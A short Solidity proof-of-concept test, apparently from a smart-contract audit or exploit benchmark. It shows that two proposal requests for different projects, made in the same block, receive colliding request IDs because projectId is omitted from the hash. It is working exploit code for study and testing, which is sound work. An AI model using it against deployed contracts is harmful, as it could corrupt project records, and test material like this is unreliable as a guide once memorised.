// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L14_r2 is ExhibitHarness {
    address constant USER = address(0xB0B);
    string constant REC = "recParam";
    string constant URL = "url";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // Deployment request IDs include projectId, so two deployment requests
        // for the same projectId are impossible (setProjectId requires a new
        // project). The reachable collision is in proposalRequest, whose
        // requestID omits projectId and relies on block.timestamp.
        bytes32 projA = keccak256("projA");
        bytes32 projB = keccak256("projB");

        vm.prank(USER);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projA, REC, URL);

        vm.prank(USER);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projB, REC, URL);

        assertEq(reqA, reqB, "proposal request IDs did not collide");

        (, bytes32 storedA,) = blueprint.getProjectInfo(projA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(projB);
        assertEq(storedA, storedB, "projects share the same requestProposalID");
    }
}
